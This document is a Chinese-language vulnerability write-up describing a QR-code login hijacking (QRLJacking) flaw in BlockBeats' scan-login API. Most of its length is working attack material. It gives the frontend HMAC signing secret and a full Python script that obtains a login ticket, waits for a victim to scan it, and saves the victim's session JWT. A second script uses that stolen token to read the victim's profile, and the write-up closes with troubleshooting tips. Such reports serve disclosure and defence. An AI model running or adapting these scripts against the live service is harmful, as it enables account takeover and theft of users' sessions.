# BlockBeats 扫码登录 QRLJacking（scanLoginId 未与轮询端绑定）

## 原理
- `GET /v2/user/getScan` 无需登录即签发 `scanLoginId`（随机 32 hex）与 `qrCodeUrl`。
- `GET /v2/user/checkScanStatus?scanLoginId=...` 同样无需登录（只需共享前端签名），
  一旦有人用 App 扫码确认，就把**确认者**的 PC 会话 JWT 返回给**轮询者**。
- 票据与轮询端零绑定：不种 cookie、不校验 device-no/version-terminal、TTL 内非一次性（可反复换 token）。
- => 攻击者出示自己的二维码，受害者扫码确认 = 攻击者拿到受害者 www 会话。

## 攻击面
| 角色 | 接口 | 鉴权 |
|---|---|---|
| 取票 | `GET https://api.blockbeats.cn/v2/user/getScan` | 仅前端公开签名 |
| 轮询 | `GET https://api.blockbeats.cn/v2/user/checkScanStatus?scanLoginId=<id>` | 仅前端公开签名（无 token/cookie） |
| 受害者确认 | `POST https://appapi.theblockbeats.info/v7/user/scan-success` | 受害者的 App access-token |
| 落地影响 | `GET https://api.blockbeats.cn/v2/user/userInfo` + 头 `token: <JWT>` | JWT |

## 签名口径（来自 www 前端 bundle `_nuxt/app.*.js`）
```
X-App-Key: bb_demo_app
secret   : bb_demo_secret_2026_01
ts       : Date.now() 毫秒
nonce    : 16 位随机
m        : GET  -> 按 key 排序的 "k=v&k2=v2"（无 query 为 ""）
           非GET -> md5(JSON.stringify(body))（无 body 为 ""）
msg      : METHOD + "|" + path + "|" + ts + "|" + nonce + "|" + m
X-Signature: HMAC_SHA256(msg, secret).hex()
X-Encrypt  : true（部分路径/工具链用 false 亦可通，二者都试）
```
注意 `path` 必须带 `/v2` 前缀（`/user/userInfo` 会 404）。

## 复现脚本（攻击者侧，仅需两次调用）
```python
import hmac, hashlib, time, secrets, json, sys
import requests

API    = "https://api.blockbeats.cn"
APPKEY = "bb_demo_app"
SECRET = "bb_demo_secret_2026_01"

s = requests.Session()
s.trust_env = False          # 关键：绕开系统/平台代理，否则 TLS 断或假 200

def hdr(method, path, query="", body=""):
    ts    = str(int(time.time() * 1000))
    nonce = secrets.token_hex(8)
    if method == "GET":
        m = "&".join(f"{k}={query[k]}" for k in sorted(query))
    else:
        m = hashlib.md5(body.encode()).hexdigest() if body else ""
    msg = f"{method.upper()}|{path}|{ts}|{nonce}|{m}"
    return {
        "X-App-Key":   APPKEY,
        "X-Timestamp": ts,
        "X-Nonce":     nonce,
        "X-Signature": hmac.new(SECRET.encode(), msg.encode(),
                                hashlib.sha256).hexdigest(),
        "X-Encrypt":   "false",
    }

# 1) 取票（零登录）
p = "/v2/user/getScan"
r = s.get(API + p, headers=hdr("GET", p), timeout=15)
d = r.json()["data"]
sid = d["scanLoginId"]
print("[+] scanLoginId:", sid)
print("[+] 把下面 URL 渲染成二维码给受害者扫：", d["qrCodeUrl"])
# https://grinup.theblockbeats.info?scanLoginId=<sid>

# 2) 匿名轮询（不带 token / 不带 cookie）
p2 = "/v2/user/checkScanStatus"
for i in range(60):                     # TTL 内轮询
    r = s.get(API + p2, params={"scanLoginId": sid},
              headers=hdr("GET", p2, {"scanLoginId": sid}), timeout=15)
    data = r.json().get("data") or {}
    print(i, "invalid=", data.get("invalid"), "user_id=", data.get("user_id"))
    tok = data.get("token") or ""
    if tok:
        print("[+] 受害者 PC JWT:", tok)
        open("victim_jwt.txt", "w").write(tok)
        break
    time.sleep(3)
```

## 验证票据是否为完整会话
```bash
# 用轮询得到的 JWT 读受害者资料
python3 - <<'EOF'
import hmac,hashlib,time,secrets,requests
API="https://api.blockbeats.cn"; AK="bb_demo_app"; SK="bb_demo_secret_2026_01"
tok=open("victim_jwt.txt").read().strip()
p="/v2/user/userInfo"; ts=str(int(time.time()*1000)); n=secrets.token_hex(8)
msg=f"GET|{p}|{ts}|{n}|"
sig=hmac.new(SK.encode(),msg.encode(),hashlib.sha256).hexdigest()
s=requests.Session(); s.trust_env=False
r=s.get(API+p,headers={"X-App-Key":AK,"X-Timestamp":ts,"X-Nonce":n,
      "X-Signature":sig,"X-Encrypt":"false","token":tok},timeout=15)
print(r.status_code, r.text)
EOF
```

## 受害者确认端（参照用，复现需自控 App 账号）
```
POST https://appapi.theblockbeats.info/v7/user/scan-success
access-token: <受害者 App access-token>
version-terminal: Android   version-code: 6710   language: zh
store-channel: WebDownload  device-no: <任意>
Content-Type: application/x-www-form-urlencoded

scanLoginId=<sid>
-> 200 {"status":0,"message":"扫码登录成功","data":{"user_id":"<uid>","invalid":0}}
```

## 判据（三态）
1. 确认前匿名轮询 → `invalid=2, user_id=0, token=""`（空白对照）
2. 受害者确认后同一匿名轮询 → `invalid=0` 且 `token` 非空、`msg="登录成功，生成了pc的token"`
3. 同票再轮询（可换 device-no/终端）→ 仍返回新 JWT  ⇒ 非一次性、不绑轮询端
4. `userInfo` + 该 JWT → 返回受害者身份  ⇒ 会话劫持落地

## 失败常见原因
- 走了代理：`TLS unexpected_eof` / 中间页假 200 → `trust_env=False` 或 `curl --noproxy '*'`
- 签名错：GET 带 query 时 `m` 必须拼入，忘记 → `{"code":40101,"message":"Invalid App Key"}`
- 用 PC token 打 appapi：401 或把已有会话顶掉（会被误读成"两套鉴权层"）
- 轮询间隔过密但票据未确认：`invalid=2` 属正常态，不是漏洞不成立
- 二维码被扫但未在 App 内点确认：票据仍为 `invalid=2`